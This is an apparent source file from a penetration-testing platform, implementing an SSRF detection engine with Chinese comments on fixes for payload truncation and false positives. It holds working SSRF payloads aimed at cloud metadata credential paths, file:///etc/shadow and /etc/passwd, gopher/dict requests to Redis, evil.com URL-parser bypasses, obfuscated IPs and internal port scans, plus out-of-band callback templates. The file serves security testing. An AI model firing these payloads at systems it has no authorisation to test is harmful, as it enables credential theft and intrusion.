# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# engines/net_ssrf_engines.py
"""net_ssrf_engines —— 由 net_engines.py（net_engines）按漏洞家族拆分而来（2026-09-30）。

原模块保留为 re-export 兼容壳；fixture 的 `module:` 字段已同步指向本模块。
"""

import re
import asyncio
import random
from urllib.parse import quote, unquote
from vulnclaw.core.utils import (
    async_get, async_post, build_attack_url, CLOUD_METADATA_ENDPOINTS,
)
from vulnclaw.core.logger import logger
from vulnclaw.core.settings import settings
from vulnclaw.core.oob_channel import local_oob_ldap_base, wait_local_oob
from vulnclaw.engines.base import BaseEngine, is_server_output
from typing import Dict, List, Optional, Tuple


class SSRFEngine(BaseEngine):
    """SSRF 服务端请求伪造检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: HTTP/HTTPS 内网 IP/段回连（127.0.0.1、10/172/192 段、IPv6）、file:// 本地文件读取、云元数据端点、dict/gopher/ftp 等非 HTTP 协议、URL 绕过与地址变形（整数/十六进制 IP、DNS rebind）；命中可由交互式回显或 OOB 盲打（Interactsh / 本地回环）确认。
    - cannot_detect: 服务端不出网且无任何回显时无法确认（OOB 无效）；加密/不可解包的 HTTPS 链路中回连特征不可见；WAF 拦截使注入参数不生效；非参数级上下文（纯 GET 无注入点）不在覆盖范围。
    - 前置条件: 存在可由服务端作为请求目标发出去的 URL 类参数（url/path/redirect/callback 等）；服务端需会出站请求（DNS/HTTP OOB 通道可用或响应会回显）；目标可达。
    """

    name = "ssrf"
    description = "SSRF 服务端请求伪造检测引擎"

    # 覆盖全部 payload（内网IP/段、云元数据、file/dict/gopher/ftp 协议、
    # URL 绕过、地址变形、内网端口扫描）。
    # 历史：原max_payloads=20 会把协议/变形/端口段整体截断，导致真实扫描
    # 与 fixture 均漏检 file://、dict://、整数 IP 绕过、SSH banner 等核心场景。
    #
    # 2026-10-06 修正：20 → 80 **仍然不够**。实际 payload 总数已增长到 **89 条**
    # （注释里"≈70 个"早已过期，恰恰是它掩盖了截断问题），而端口扫描段
    # （SSH/MySQL/PostgreSQL/Redis/MongoDB/ES/Kafka/Zookeeper/Memcached）
    # 的起始索引**正好是 80** ⇒ `payloads[:80]` 只取索引 0..79，
    # **整段 9 条端口 payload 被整段切掉**（实测 `get_payloads('url')`
    # 返回 80 条且不含任何 `:22`）。
    # 症状：`tests/fixtures/engines/ssrf.yaml::ssh_banner_reflected`
    # 在 fixture_health_check 里长期报 BAD（假正例）——
    # **不是 fixture 写错，是引擎够不着那个 payload**。
    #
    # ⇒ 改为不设上限（None = 全量）。理由：SSRF 的判定是"任一payload 命中"
    #   ⇒ 截断只损失覆盖、不产生误报；端口扫描段承载的是内网服务识别能力，
    #   砍掉等于能力回退。慢速场景仍由 is_static（payloads[:8]）与
    #   compliant 模式（每 payload sleep 0.3）另行控制，不受此处影响。
    # 回归锁：tests/test_ssrf_payload_coverage.py 断言端口段全量可达。
    max_payloads = None  # 全量（89 条）——勿再改小，会切掉端口扫描段

    # 优先测试的参数名
    priority_params = [
        "url", "path", "redirect", "redirect_uri", "callback", "return",
        "next", "goto", "src", "source", "file", "load", "fetch",
        "proxy", "dest", "target", "link", "href", "image", "img",
        "avatar", "profile_picture", "photo", "cover", "thumbnail",
        "download", "export", "import", "backup", "restore",
        "webhook", "callback_url", "return_url", "success_url",
        "failure_url", "error_url", "cancel_url"
    ]

    # ===== SSRF Payload =====
    payloads = [
        # ===== 内网 IP 探测 =====
        ("http://127.0.0.1", "localhost"),
        ("http://127.0.0.1:80", "localhost:80"),
        ("http://127.0.0.1:8080", "localhost:8080"),
        ("http://127.0.0.1:443", "localhost:443"),
        ("http://0.0.0.0", "0.0.0.0"),
        ("http://localhost", "localhost域名"),
        ("http://localhost:8080", "localhost域名:8080"),
        ("http://[::1]", "IPv6 localhost"),
        ("http://[::1]:8080", "IPv6 localhost:8080"),

        # ===== 内网 IP 段 =====
        ("http://10.0.0.1", "10.0.0.1"),
        ("http://10.0.0.1:80", "10.0.0.1:80"),
        ("http://10.0.0.2", "10.0.0.2"),
        ("http://172.16.0.1", "172.16.0.1"),
        ("http://172.17.0.1", "172.17.0.1"),
        ("http://172.18.0.1", "172.18.0.1"),
        ("http://192.168.1.1", "192.168.1.1"),
        ("http://192.168.1.1:80", "192.168.1.1:80"),
        ("http://192.168.0.1", "192.168.0.1"),
        ("http://192.168.100.1", "192.168.100.1"),

        # ===== 云元数据（统一权威清单，避免与云容器/业务逻辑引擎硬编码不一致） =====
        *CLOUD_METADATA_ENDPOINTS,

        # ===== 文件协议 =====
        ("file:///etc/passwd", "file协议-passwd"),
        ("file:///etc/hosts", "file协议-hosts"),
        ("file:///proc/self/environ", "file协议-environ"),
        ("file:///c:/windows/win.ini", "file协议-win.ini"),
        ("file:///etc/shadow", "file协议-shadow"),
        ("file:///var/log/apache/access.log", "file协议-apache日志"),
        ("file:///var/log/nginx/access.log", "file协议-nginx日志"),

        # ===== 其他协议 =====
        ("dict://127.0.0.1:6379/info", "dict协议-Redis"),
        ("dict://127.0.0.1:3306", "dict协议-MySQL"),
        ("dict://127.0.0.1:5432", "dict协议-PostgreSQL"),
        ("gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a", "gopher协议-Redis"),
        ("ftp://127.0.0.1", "ftp协议"),
        ("ftp://127.0.0.1:21", "ftp协议:21"),
        ("ftp://anonymous:anonymous@127.0.0.1", "ftp匿名登录"),
        ("http://localhost:9200", "Elasticsearch"),
        ("http://localhost:5601", "Kibana"),
        ("http://localhost:9090", "Prometheus"),
        ("http://localhost:3000", "Grafana"),
        ("http://localhost:8080/actuator/env", "Spring Actuator"),
        ("http://localhost:8080/druid/index.html", "Druid监控"),

        # ===== URL 绕过 =====
        ("http://127.0.0.1@evil.com", "@绕过"),
        ("http://evil.com@127.0.0.1", "@绕过反向"),
        ("http://127.0.0.1#evil.com", "#绕过"),
        ("http://127.0.0.1.evil.com", "域名伪装"),
        ("http://127.0.0.1%23evil.com", "%23绕过"),
        ("http://127.0.0.1%2f..", "路径绕过"),
        ("http://127.0.0.1/../evil.com", "目录绕过"),
        ("http://127.0.0.1:80@evil.com", "端口绕过"),

        # ===== DNS rebind / 通配解析域名（解析到 127.0.0.1，绕过域名黑名单）=====
        ("http://127.0.0.1.nip.io", "DNS rebind(nip.io)"),
        ("http://localtest.me", "DNS rebind(localtest.me)"),
        ("http://rebind-vlcc.internal", "DNS rebind(内网域名)"),

        # ===== 地址变形（整数/十六进制/短IP/八进制） =====
        ("http://2130706433", "整数IP-127.0.0.1"),
        ("http://2130706433:8080", "整数IP-127.0.0.1:8080"),
        ("http://0x7f000001", "十六进制IP"),
        ("http://0x7f000001:8080", "十六进制IP:8080"),
        ("http://0x7f.0.0.1", "十六进制分段IP"),
        ("http://0x7f.0.0.1:8080", "十六进制分段IP:8080"),
        ("http://127.1", "短IP"),
        ("http://127.1:8080", "短IP:8080"),
        ("http://0177.0.0.1", "八进制IP"),
        ("http://0177.0.0.1:8080", "八进制IP:8080"),

        # ===== 内网端口扫描 =====
        ("http://127.0.0.1:22", "SSH端口"),
        ("http://127.0.0.1:3306", "MySQL端口"),
        ("http://127.0.0.1:5432", "PostgreSQL端口"),
        ("http://127.0.0.1:6379", "Redis端口"),
        ("http://127.0.0.1:27017", "MongoDB端口"),
        ("http://127.0.0.1:9200", "Elasticsearch端口"),
        ("http://127.0.0.1:9092", "Kafka端口"),
        ("http://127.0.0.1:2181", "Zookeeper端口"),
        ("http://127.0.0.1:11211", "Memcached端口"),
    ]

    # ===== Payload 家族保全（2026-10-31 fixer8791net：poc_meta_lab 8791 归因）=====
    # 根因链（实测 probe_ssrf_limit.py）：
    #   phases_taskgen.py:3427  crawl_noparam_ssrf 任务写死 `"payload_limit": 10`
    # → phases_executor.py:3304 `engine.max_payloads = payload_limit`（=10）
    # → base.py:807 `result = payloads[:max_count]` —— **无家族语义的硬截断**。
    # 本类 payload 顺序：内网 IP(0-8) / 内网段(9-18) / **云元数据(19+)** / file /
    # 协议 / 绕过 / DNS rebind / 地址变形 / 端口扫描(80+)。payloads[:10] 全是
    # 内网 IP 与 10.0.0.1，**整段 169.254.169.254 永远发不出去**。
    # poc_meta_lab /api/fetch（scripts/poc_meta_lab.py:171）只认 "169.254.169.254"
    # ⇒ 复扫 ran 但 findings=0，8.2s 全耗在 :615 `wait_local_oob(timeout=8)` 空等上。
    # 实测：limit=10→None、limit=5→None、limit=20→SSRF(AWS EC2 元数据)/High、
    #       limit=None→SSRF(AWS EC2 元数据)/High 0.029s。
    # 修法：截断后按家族补齐代表载荷（只增不减）。SSRF 判定是「任一 payload 命中 +
    # 响应特征匹配」，补载荷只提高召回、不产生误报（误报由 SSRF_INDICATORS 把关）。
    SSRF_PAYLOAD_FAMILY_REPS = (
        "http://169.254.169.254/latest/meta-data/",                    # 云元数据 AWS
        "http://metadata.google.internal/computeMetadata/v1/",         # 云元数据 GCP
        "http://169.254.169.254/metadata/instance?api-version=2021-02-01",  # Azure
        "file:///etc/passwd",                                          # file 协议
        "dict://127.0.0.1:6379/info",                                  # dict 协议
        "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a",         # gopher 协议
        "http://127.0.0.1@evil.com",                                   # URL 绕过
        "http://127.0.0.1.nip.io",                                     # DNS rebind
        "http://2130706433",                                           # 地址变形
        "http://127.0.0.1:22",                                         # 内网端口扫描
    )

    def get_payloads(self, param: str = None, max_count: int = None):
        """家族保全版截断（覆盖 base.py:796）。

        base.py:807 的 `payloads[:max_count]` 会把云元数据/协议/变形/端口段整段
        切掉（依据见 SSRF_PAYLOAD_FAMILY_REPS 上方注释与 probe_ssrf_limit.py 实测）。
        此处在**原预算内**按家族替换出席位：
          · 缺席家族的代表排在**最前**（超时/早停场景下先拿到高价值家族）；
          · 再用原 head 补满预算；**总数恒等于原 `_limit`，一条不多发**。

        这也是 tests/test_engines_core.py:1503（负例请求数上限 10）与
        tests/test_engine_adversarial.py:153（500 基线 ≤14）的硬约束所在：
        「保家族」绝不能变成「多发请求」。因此修法是**预算内替换**而不是追加 ——
        总数严格不超过原 `_limit`，只把 head 里同家族的冗余成员让位给缺席家族的代表。
        """
        _limit = max_count if max_count is not None else self.max_payloads
        head = list(super().get_payloads(param, _limit) or [])
        if _limit is None:
            return head
        try:
            _have = {str(p[0]) for p in head if p}
            _missing = []
            for rep in self.SSRF_PAYLOAD_FAMILY_REPS:
                if rep in _have:
                    continue
                for item in self.payloads or ():
                    if item and str(item[0]) == rep:
                        _missing.append(item)
                        _have.add(rep)
                        break
            if not _missing:
                return head
            # 家族代表优先打头（先到先 Engineering：超时/早停场景下先拿到高价值家族），
            # 再用 head 补齐到原预算；缺失家族多于预算时只保留代表，总数恒定不增。
            if len(_missing) >= _limit:
                return [tuple(x) for x in _missing[:_limit]]
            return [tuple(x) for x in _missing] + head[: max(0, _limit - len(_missing))]
        except Exception:  # noqa: BLE001 - 保全失败退回基类结果，绝不影响主流程
            return head

    # ===== SSRF 响应特征 =====
    SSRF_INDICATORS = [
        # 云元数据特征
        'ami-id', 'instance-id', 'public-keys', 'security-credentials',
        'meta-data', 'user-data', 'instance-identity',
        'computeMetadata', 'project-id', 'service-accounts',
        'ram/security-credentials', 'instance', 'api-version',

        # 内网服务特征
        'Redis', 'redis_version', 'MySQL', 'PostgreSQL', 'MongoDB',
        'Elasticsearch', 'Kibana', 'Prometheus', 'Grafana',
        'Druid', 'Stat Monitor', 'Zookeeper', 'Kafka',

        # 文件内容特征
        'root:', 'nobody:', 'daemon:', 'bin:',
        'internal_secret',  # 靶场/自建服务 SSRF 回显特征
        'Windows Registry', 'HKEY_LOCAL_MACHINE',
        '127.0.0.1', 'localhost',

        # 协议特征
        'ssh-rsa', 'SSH', 'ssh',
        '220', 'HELO', 'EHLO',
    ]

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        """
        检测 SSRF 漏洞

        检测流程：
        1. 快速探测：识别可能的 SSRF 参数
        2. 逐个测试 Payload
        3. 检测响应特征
        4. WAF 检测与绕过
        """
        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)

        # ===== 1. 快速探测：识别 SSRF 参数 =====
        if not await self._is_ssrf_param(url, param, parsed_query, session):
            self.log_debug(f"参数 {param} 不像是 SSRF 参数，跳过检测")
            return None

        # ===== 2. 获取 Payload =====
        payloads = self.reorder_payloads_by_param(param)

        # 如果是静态资源，减少 Payload
        if is_static:
            payloads = payloads[:8]

        # ===== 2.5 OOB 盲打通道（Interactsh 或本地回环，⑦）=====
        # 注入 http://<scanid>.<interactsh-domain>/ 到 url/redirect/file 参数，
        # DNS/HTTP 轮询命中即确认真 SSRF（不依赖响应回显，天然抗 WAF/CDN 过滤）；
        # 私网目标启用本地回环（settings.oob_base_url）时走 127.0.0.1 监听器闭环。
        interactsh_domain = kwargs.get('interactsh_domain', None)
        from vulnclaw.config import settings as _st
        _local_loop_active = bool(str(_st.oob_base_url or "").strip())
        if interactsh_domain or _local_loop_active:
            oob_finding = await self._test_ssrf_oob(
                url, param, parsed_query, session, interactsh_domain
            )
            if oob_finding:
                return oob_finding

        # ===== 3. 主检测循环 =====
        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                # 2026-10-18：控制面哨兵（[REQUEST-FAILED] / [REQUEST-DEDUPLICATED] /
                # [REQUEST-BREAKER] / [REQUEST-BUDGET] / Blocked by egress/…）不是服务端输出，
                # 其正文里的 127.0.0.1 / localhost 只是框架在自述"我没真的发出去"。
                # 跳过本 payload —— **只收紧"本次无可用证据"，不放宽任何判定口径**：
                # 两侧都是真实响应时，下方 _has_ssrf_indicator / 云元数据 / diff 分支行为不变。
                if not is_server_output(status, text):
                    self.log_debug(f"非服务端响应 (status={status})，跳过 payload: {payload[:30]}")
                    continue

                # ===== 检测 WAF =====
                waf_type = await self.detect_waf(text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        return bypass_result
                    continue

                # ===== 检测 SSRF 响应特征（剥离 payload 反射后再匹配，防回显型误报）=====
                stripped_text = self._strip_payload_refl(text, payload)
                if self._has_ssrf_indicator(stripped_text):
                    evidence = self._extract_ssrf_evidence(text, payload)
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF({desc})',
                        'engine_confidence': '高',
                        'severity': 'High',
                        'confidence': 'high',
                        'evidence': evidence,
                        'diff_ratio': 0.5
                    }

                # ===== 检测云元数据 =====
                if self._is_cloud_metadata(stripped_text):
                    # 2026-10-19（去重）：云元数据命中即返回。原实现会继续落到
                    # 下方"响应长度异常"分支 —— 同一条 URL 对同一 payload 产出
                    # 两个 finding（云元数据 + 疑似），第二个纯属噪声。
                    # _is_cloud_metadata 命中本身就是"响应内容异常"的真信号，
                    # 不需要再靠长度 diff 补一刀。
                    _cm_diff, _cm_ratio = self.has_response_diff(
                        normal_resp,
                        (status, text, {}),
                        threshold=0.3
                    )
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-云元数据({desc})',
                        'engine_confidence': '高',
                        'evidence': f"检测到云元数据: {self._extract_cloud_metadata(text)}",
                        'diff_ratio': _cm_ratio,
                        'cloud_metadata': True
                    }

                # ===== 检测响应长度异常 =====
                # ⚠️ 2026-10-28 靶场实测：此分支原本是
                #     `if has_diff and len(text) > 100:` ⇒ 报 `SSRF-疑似`
                # **这是恒真判据**：把 `http://127.0.0.1` 之类的 payload 注入
                # 任意参数（哪怕目标根本不发请求），响应长度也必然变化
                # （payload 字符串本身被回显/被拼进查询）。
                # 实测后果（hard_lab，9 个 GT 端点）：
                #   · `/input_xss?q=` 被报成 `SSRF-疑似(localhost:80)`
                #   · `/ssrf?url=` 反而报成 `命令注入-疑似`
                # 即"长度变化"既产生误报、又掩盖真类型。
                #
                # 现在：长度变化**只能作为"值得继续验证"的信号**，
                # 不能单独产出 SSRF finding。要成立必须另有真证据：
                #   ① 响应体里出现内网服务特征（banner / 元数据键 / 内网 HTML）；
                #   ② OOB 通道收到回连（由调用方/make_probe 闭环判定）。
                # 拿不到真证据 ⇒ **不报**（fail-closed），只留 debug 线索。
                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.3
                )
                if has_diff and len(text) > 100:
                    real_evidence = self._ssrf_reply_evidence(text)
                    if not real_evidence:
                        # 只有长度变化，没有内网回显特征 ⇒ 不足以判 SSRF
                        self.log_debug(
                            f"SSRF 长度变化 {diff_ratio:.1%} 但无内网回显特征 "
                            f"⇒ 不判（反射/回显不足以证明服务端出站）: {param}")
                        continue
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'SSRF-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且命中内网回显特征: {real_evidence}"),
                        'diff_ratio': diff_ratio,
                        'ssrf_reply_evidence': real_evidence,
                    }

            except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                self.log_debug(f"SSRF 检测异常 {param}: {e}")

        return None

    async def _is_ssrf_param(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session
    ) -> bool:
        """判断参数是否可能用于 SSRF"""
        # 检查参数名
        for p in self.priority_params:
            if p == param.lower():
                return True

        # 2026-10-19（误报放大器修复，fail-closed）：参数值本身是 URL 形态
        # （http(s):// 或协议相对 // 开头）⇒ 该参数承载的是"请求目标"，
        # 是 SSRF 的高置信召回信号，无需探测直接放行。
        original_value = ""
        try:
            from urllib.parse import parse_qs as _parse_qs, urlsplit as _urlsplit
            _query = _urlsplit(url).query or parsed_query or ""
            original_value = (_parse_qs(_query).get(param) or [""])[0]
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")
        value_lower = (original_value or "").strip().lower()
        if value_lower.startswith(("http://", "https://", "//")):
            return True

        # 尝试简单的 SSRF 探测
        try:
            test_payload = "http://127.0.0.1:8080"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await async_get(test_url, session=session, timeout=5)

            if isinstance(resp, tuple):
                text = resp[1]
            else:
                text = await resp.text()

            # 如果响应中包含 URL 相关关键词，可能是 SSRF
            url_keywords = ['http', 'url', 'redirect', 'location', 'fetch']
            if any(kw in text.lower() for kw in url_keywords):
                return True
            # 2026-10-19：探测响应直接命中 SSRF 指标（云 metadata / 内网特征）
            # ⇒ 服务端把我们注入的目标请求出去并返回了特征内容，这是内容级证据
            # （与 _has_ssrf_indicator 同源），属强召回信号，非报告层硬补。
            if self._has_ssrf_indicator(text):
                return True
        except Exception:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
            logger.debug("suppressed exception (engine audit)")

        # 2026-10-19：兜底由 return True 改为 return False（fail-closed）。
        # 原逻辑"证明不了是 SSRF 参数就当它是" ⇒ payload 打任意参数（误报放大器）；
        # 上面已有三路召回信号：① 参数名 priority_params ② 探测响应含 URL 关键词
        # ③ 参数值本身是 URL 形态。三路都不命中 ⇒ 按"非 SSRF 参数"跳过。
        return False

    @staticmethod
    def _strip_payload_refl(text: str, payload: str) -> str:
        """剥离响应中 payload 的反射形态，返回剩余文本（防回显型误报）。

        与 K 轮'响应出现次数 > payload 内嵌次数才算命中的防御一致：
        payload 里的 localhost/127.0.0.1 被页面原样回显时不构成 SSRF 特征。
        """
        if not text or not payload:
            return text or ""
        out = text
        for form in {
            payload,
            quote(payload, safe=""),
            unquote(payload),
            payload.replace("@", "%40"),
        }:
            if form:
                out = out.replace(form, "")
        return out

    def _has_ssrf_indicator(self, text: str) -> bool:
        """检测 SSRF 响应特征"""
        text_lower = text.lower()
        for indicator in self.SSRF_INDICATORS:
            if indicator.lower() in text_lower:
                return True
        return False

    def _extract_ssrf_evidence(self, text: str, payload: str) -> str:
        """提取 SSRF 证据"""
        # 提取 Payload 中的域名/IP
        url_match = re.search(r'http://([^/\s"\']+)', payload)
        if url_match:
            target = url_match.group(1)
            if target in text:
                return f"响应中包含目标地址: {target}"

        # 提取云元数据特征
        for indicator in ['ami-id', 'instance-id', 'meta-data', 'user-data']:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        return text[:200]

    def _is_cloud_metadata(self, text: str) -> bool:
        """检测是否为云元数据响应"""
        cloud_indicators = [
            'ami-id', 'instance-id', 'security-credentials',
            'meta-data', 'user-data', 'instance-identity',
            'computeMetadata', 'project-id', 'service-accounts',
            'ram/security-credentials'
        ]
        text_lower = text.lower()
        for indicator in cloud_indicators:
            if indicator.lower() in text_lower:
                return True
        return False

    #: 内网服务/系统文件的**回显特征**（只有真被服务端取回才会出现）。
    #: 为什么必须白名单而不是"长度变化"：payload 字符串被目标页面反射
    #: （`<input value="http://127.0.0.1">`）同样让长度变化，但**什么都没证明**。
    #: 这些串的共同点：它们只可能来自**被请求的那个内网目标**的响应体。
    _SSRF_REPLY_SIGNS: tuple = (
        # Linux 系统文件
        "root:x:0:0", "root:*:0:0", "daemon:/usr/sbin",   # /etc/passwd
        "PATH=/", "HOSTNAME=", "PWD=/",                    # /proc/self/environ
        # Windows 系统文件
        "[fonts]", "[extensions]", "for 16-bit app support",  # win.ini
        # SSH / 常见服务 banner
        "SSH-2.0-", "SSH-1.99-",
        # Redis / MongoDB / MySQL / PostgreSQL 特征
        "-ERR unknown command", "redis_version:", "# Server",
        "It looks like you are trying to access MongoDB",
        "mysql_native_password",
        # 云元数据（AWS/GCP/Azure/阿里云）键名
        "ami-id", "instance-id", "iam/security-credentials",
        "computeMetadata", "metadata.google.internal",
        "instance/attributes", "Metadata-Flavor",
        "100.100.100.200", "latest/meta-data",
        # Elasticsearch / Kafka / Zookeeper / Memcached
        '"cluster_name"', '"number_of_nodes"', "Zookeeper version",
        "STAT pid", "STAT version",
    )

    def _ssrf_reply_evidence(self, text: str) -> str:
        """从响应体里找**只可能来自内网目标**的回显特征。

        返回命中的特征串（截断），找不到返回空串。

        为什么不能用"响应长度变化"代替：那是**恒真判据** ——
        把 payload 注入任意参数，目标页面只要回显该参数，长度就变了。
        实测（hard_lab）：`/input_xss?q=` 因此被报成 `SSRF-疑似(localhost:80)`。
        """
        body = str(text or "")
        if not body:
            return ""
        low = body.lower()
        for sign in self._SSRF_REPLY_SIGNS:
            if sign.lower() in low:
                return sign[:60]
        # 云元数据走既有提取器（它有自己的键表）
        try:
            cm = self._extract_cloud_metadata(body)
            if cm:
                return ("cloud_metadata:%s" % str(cm)[:50])
        except Exception:  # noqa: BLE001 - 提取器异常不影响主判定
            pass
        return ""

    def _extract_cloud_metadata(self, text: str) -> str:
        """提取云元数据内容；**没匹配到就返回空串**。

        ⚠️ 2026-10-28 靶场实测修正：原实现是
            `return '\\n'.join(result[:5]) if result else text[:200]`
        —— 最后那个 `else text[:200]` 让它**永远非空**（返回响应前 200 字节），
        于是任何调用方都会"检测到云元数据"。这是**恒真判据**：
        实测把 `<input value="http://127.0.0.1">` 判成 `cloud_metadata`。
        同类问题在本仓库已出现 4 次（`_chain_upload` / `agent_coordinator`
        上传 / 本文件的长度变化判据 / 本函数），共同点都是"兜底返回值让判据恒真"。
        """
        lines = str(text or "").split('\n')
        result = []
        for line in lines:
            if any(kw in line.lower() for kw in
                   ('ami-id', 'instance-id', 'meta-data', 'user-data')):
                result.append(line)
            if len(result) >= 5:
                break
        return '\n'.join(result[:5]) if result else ""

    # ============================================================
    # OOB 盲打通道（Interactsh，⑦）
    # ============================================================
    OOB_PAYLOADS = [
        ("http://{scan_id}.{domain}/", "OOB-DNS/HTTP外带"),
        ("http://{scan_id}.{domain}/ssrf-probe", "OOB-HTTP路径探测"),
        ("http://{scan_id}.{domain}:80/?q=1", "OOB-HTTP带参探测"),
        ("https://{scan_id}.{domain}/", "OOB-HTTPS外带"),
    ]

    def _gen_scan_token(self) -> str:
        """生成短且唯一的 scan_id 用于 OOB 命中配对"""
        return f"sr{random.randint(100000, 999999)}"

    async def _test_ssrf_oob(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        interactsh_domain: str
    ) -> Optional[Dict]:
        """OOB 盲打：向 url/redirect/file 参数注入 http://<scanid>.<interactsh-domain>/

        判定逻辑：
        1. 注入唯一 scan_id 前缀域名，后端若发起请求会触发 DNS 解析与 HTTP 回调；
        2. 短轮询 Interactsh，命中（DNS/HTTP 回调包含 scan_id）即确认真 SSRF；
        3. 未命中返回 None，交由 verify 阶段 do_oob_poll 钩子做长轮询确认。

        本地回环模式：目标在本机/私网时（settings.oob_base_url 已由 scan_runner
        按目标判定启用），远端外带域不可达 → 注入 http://127.0.0.1:{port}/{scan_id}
        并轮询本机 hits 文件，命中即本地实锤。
        """
        from vulnclaw.config import settings as _st
        _local_base = str(_st.oob_base_url or "").strip().rstrip("/")
        _local_hits = str(getattr(_st, "oob_hits_file", "") or "").strip()
        _local_ldap = local_oob_ldap_base()
        # 2026-10-31 修复（eval_prf 8090 `/ssrf-blind?url=` 唯一 FN）：
        # 旧门槛是 `not (_local_base and _local_ldap)` ⇒ **要求 HTTP 与 LDAP 双通道就绪**。
        # 但两者服务的是不同命中形态：HTTP 路径回连（本函数的 HTTP SSRF 盲打）与
        # LDAP/JNDI 回连（cmdi/log4shell 用）。HTTP 盲打只需要 HTTP 监听器 + hits 文件
        # 即可闭环，与 LDAP 无关。而 scripts/eval_prf.py:_start_local_oob 只起 HTTP
        # 监听器、从不调用 core.oob_channel.enable_local_oob ⇒ `local_oob_ldap_base()`
        # 恒为 "" ⇒ 该门槛恒不成立，本地分支**从未执行过**：盲 SSRF 只能靠响应回显
        # 判定，而 /ssrf-blind 的响应恒为 `<html><body>ok</body></html>`（零回显）⇒ 必然 FN。
        # 修法：本地分支只要求「HTTP 基址 + hits 文件」；LDAP 基址仅用于标注命中通道。
        # fail-closed 语义不变：两者皆无时照样直接 return None，不注入、不猜测。
        _local_ready = bool(_local_base and _local_hits)

        if not interactsh_domain and not _local_ready:
            return None

        from vulnclaw.modules.vuln_scanner.oob_interactsh import get_interactsh_poll

        scan_id = self._gen_scan_token()
        # P0 熔断：外发被封禁时整段跳过——不发注定无回连的注入请求，也不空等轮询
        from vulnclaw.core.oob_channel import is_oob_blocked, target_key_from_url
        _oob_target = target_key_from_url(url)
        if is_oob_blocked(_oob_target):
            logger.debug(f"SSRF OOB 熔断生效，跳过 {url} 的带外盲打")
            return None

        # ===== 本地回环：私网目标用 127.0.0.1 监听器闭环，不走 Interactsh =====
        # 入口条件同上：只要求 HTTP 监听器就绪（`_local_ready`），LDAP 与 HTTP 盲打无关。
        if _local_ready:
            oob_records = []
            for oob_url, desc in (
                (f"{_local_base}/{scan_id}/", "SSRF-本地HTTP回连"),
                (f"{_local_base}/{scan_id}/ssrf-probe", "SSRF-本地路径探测"),
            ):
                attack_url = build_attack_url(url, param, oob_url, parsed_query)
                try:
                    resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
                    if isinstance(resp, tuple):
                        oob_records.append((oob_url, resp[0]))
                except Exception as e:  # noqa: BLE001 - T15: 容错路径，单点异常不得中断主流程
                    logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")
            if not oob_records:
                return None
            # 命中必须来自 hits 通道的**真实回连**（wait_local_oob 轮询 hits 文件），
            # 不接受"发出去就算命中"——本机不 fetch 时 hits 为空，仍 return None。
            if await wait_local_oob(scan_id, timeout=8):
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_records[0][0],
                    'type': 'SSRF-OOB本地回环确认',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"本地监听器命中 scan_id={scan_id}"
                        f"（{'HTTP/TCP' if _local_ldap else 'HTTP'} 回连）: "
                        f"{oob_records[0][0]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }
            return None

        # 命中与扫描周期隔离：OOB 命中记录以 scan_id 前缀标识
        oob_records = []

        # 见 docs/records/incidents/2026-09-29-oob-webhook-url-false-negative.md —— webhook 通道的 domain 是 **URL 形态**（`webhook.site/<uuid>`），按 DNS 型模板拼会投递不到该 token 的收件箱 ⇒ 可达 SSRF 一律被误判成待人工复核。故 URL 型通道拼成「<host>/<uuid>/<scan_id>」（与 _poll_webhook「uuid 之后第一段 = token」同口径）；DNS 型沿用原模板。
        _dom = str(interactsh_domain or "").strip()
        if "/" in _dom:
            _host, _uid = _dom.split("/", 1)
            _probe_targets = [
                (f"http://{_host}/{_uid}/{scan_id}/", "OOB-HTTP外带"),
                (f"https://{_host}/{_uid}/{scan_id}/", "OOB-HTTPS外带"),
                (f"http://{_host}/{_uid}/{scan_id}/ssrf-probe", "OOB-HTTP路径探测"),
            ]
        else:
            _probe_targets = [
                (tpl.format(scan_id=scan_id, domain=_dom), d) for tpl, d in self.OOB_PAYLOADS
            ]

